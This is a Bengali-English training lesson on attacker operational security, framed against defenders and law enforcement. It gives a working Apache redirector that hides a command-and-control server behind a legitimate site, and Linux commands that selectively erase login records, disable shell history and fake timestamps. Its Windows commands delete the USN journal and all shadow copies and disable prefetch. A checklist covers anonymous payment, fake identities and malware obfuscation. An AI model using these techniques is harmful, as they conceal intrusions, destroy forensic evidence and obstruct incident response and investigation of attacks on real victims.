# ক্লাস ২১: Advanced OPSEC — Anti-Forensics, Attribution Resistance 🕵️

> **লেভেল:** Elite | **পূর্বশর্ত:** Linux, networking, forensics basics

---

## 🎯 এই ক্লাসে যা শিখব

- OPSEC (Operational Security) framework
- Digital footprint minimization
- Anti-forensics techniques
- Attribution resistance methods
- Secure infrastructure setup
- Log evasion ও cleanup
- APT-level operational security

---

## 🛡️ OPSEC Framework (5-Step Process)

```
1. Identify Critical Information
   → What must NOT be exposed?
   → IP addresses, identities, TTPs, timing

2. Analyze Threats
   → Who is looking for us? (SOC, DFIR team, Law Enforcement)
   → What tools do they use?

3. Analyze Vulnerabilities
   → Where can we be detected/identified?

4. Assess Risk
   → Likelihood × Impact

5. Apply Countermeasures
   → Reduce exposure
```

---

## 🌐 Anonymous Infrastructure

```bash
# Infrastructure Setup Levels:

# Level 1: Basic (VPN)
# └── VPN + TOR → 2 hops, basic anonymity

# Level 2: Intermediate (Redirectors)
# └── Attacker → CDN/Redirector → C2 Server
#     - CDN hides real C2 IP
#     - Domain fronting (if allowed by CDN)
#     - Multiple hop redirectors

# Level 3: Advanced (APT-style)
# └── Attacker (Air-gapped VM)
#     → TOR hidden service
#     → Bulletproof hosting VPS
#     → Compromised legitimate server (hop)
#     → C2 (cloud provider, blends in)

# Domain Fronting setup (Cloudflare)
# Cloudflare → legitimate domain → forward to our C2
# Network sees only Cloudflare IP!

# Setup:
# 1. Domain register করুন (privacy protection)
# 2. Cloudflare free plan
# 3. C2 → Cloudflare Worker → your server
```

### Redirector Setup

```bash
# Apache mod_rewrite redirector
# Analysts-কে legit site দেখায়, agent-কে real C2

# /etc/apache2/sites-available/redirector.conf
cat > /etc/apache2/sites-enabled/redirector.conf << 'EOF'
<VirtualHost *:443>
    SSLEngine On
    SSLCertificateFile /etc/letsencrypt/live/domain.com/fullchain.pem
    SSLCertificateKeyFile /etc/letsencrypt/live/domain.com/privkey.pem

    RewriteEngine On
    RewriteCond %{HTTP_USER_AGENT} "Mozilla/5.0 \(compatible; agent/1.0\)" [NC]
    RewriteRule ^(.*)$ https://REAL-C2-IP:443%{REQUEST_URI} [P,L]

    # Default: send to legitimate website
    RewriteRule ^(.*)$ https://legitimate-company.com%{REQUEST_URI} [P,L]

    ProxyPassReverse / https://legitimate-company.com/
</VirtualHost>
EOF
```

---

## 🧹 Anti-Forensics

### Log Evasion

```bash
# Linux log locations
/var/log/auth.log     # Authentication logs
/var/log/syslog       # System logs
/var/log/secure       # SSH/sudo logs (RHEL)
/var/log/utmp         # Current logins
/var/log/wtmp         # Login history
/var/log/lastlog      # Last login per user
~/.bash_history       # Shell history

# Log wipe (BE CAREFUL - obvious to forensics!)
# shred -u /var/log/auth.log  # Bad! causes suspicion

# Better approach: selective removal
# Remove only our entries, keep others intact

# wtmp manipulation
# utmpdump /var/log/wtmp | grep -v "our_ip" | utmpdump -r > /tmp/wtmp.new
# mv /tmp/wtmp.new /var/log/wtmp

# History disable (before doing anything)
unset HISTFILE
export HISTSIZE=0
set +o history

# Timestamp manipulation
touch -t 202301010000 /var/log/syslog  # Fake timestamp

# Disk artifact wipe
shred -vzn 3 /path/to/stolen/file  # Secure delete

# RAM-only operations (no disk artifacts)
# Run tools from /dev/shm or /tmp/tmpfs (memory filesystem)
mount -t tmpfs tmpfs /mnt/ramdir
# Do work here → no disk writes
umount /mnt/ramdir
```

### Windows Anti-Forensics

```powershell
# Windows event log selective clearing
# Specific entries মুছুন, সব না

# Security log থেকে আমাদের login events মুছুন
$events = Get-WinEvent -LogName Security -FilterXPath "*[System[(EventID=4624)]]"
# Target events identify করুন → তারপর selective clear

# Prefetch disable করুন (execution evidence)
Set-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management\PrefetchParameters' `
    -Name EnablePrefetcher -Value 0

# USN Journal (NTFS change log) clear করুন
fsutil usn deletejournal /D C:

# Volume Shadow Copy (backup) delete করুন
vssadmin delete shadows /all /quiet

# MFT ($MFT) manipulation: timestamps change করুন
# Timestomp via Metasploit: timestomp file.exe -m "01/01/2020 01:01:01"

# Memory artifact evasion: heap encryption during sleep
# → Cobalt Strike malleable profile / sleep mask
```

---

## 🔍 Attribution Resistance

```python
#!/usr/bin/env python3
# TTP diversification to avoid fingerprinting

# APTs are fingerprinted by their TTPs:
# - Unique tools (custom malware families)
# - C2 protocols
# - Infrastructure patterns
# - Working hours (timezone!)
# - Language artifacts (comments in code)
# - Code reuse (compiler fingerprints)

class OPSECChecklist:

    infrastructure = [
        "VPS পেমেন্ট: Monero (XMR) cryptocurrency",
        "Domain: Njalla বা অন্য privacy registrar",
        "No PII: fake name/address (legally gray in some countries)",
        "Fresh VPS for each engagement",
        "Redirect chains: attacker → TOR/VPN → redirector → C2",
        "C2 IP কখনো expose করবেন না সরাসরি",
    ]

    malware = [
        "Custom tools prefer করুন (public tools fingerprinted)",
        "Obfuscation: strings, function names",
        "Polymorphic shellcode",
        "Code comments: কখনো আপনার language-এ লিখবেন না",
        "Compiler options randomize করুন",
        "Build environment: isolated VM",
        "Never test on VirusTotal (IP logged!)",
        "Test on local AV scanner only",
    ]

    operations = [
        "Working hours: target timezone অনুযায়ী",
        "C2 sleep: business hours-এ beacon করুন",
        "Jitter: predictable timing avoid করুন",
        "Minimize noise: targeted commands শুধু",
        "In/out: minimum footprint",
        "No persistent if not needed",
    ]

checklist = OPSECChecklist()
print("Infrastructure OPSEC:")
for item in checklist.infrastructure:
    print(f"  □ {item}")
```

---

## ✅ চেকলিস্ট

- [ ] OPSEC 5-step framework বুঝেছি
- [ ] Redirector দিয়ে C2 IP hide করতে পারি
- [ ] Linux logs selective erase করতে পারি
- [ ] Windows timestamp manipulation বুঝেছি
- [ ] Attribution resistance techniques জানি
- [ ] Cryptocurrency payment method বুঝেছি
- [ ] APT-style multi-hop infrastructure design করতে পারি
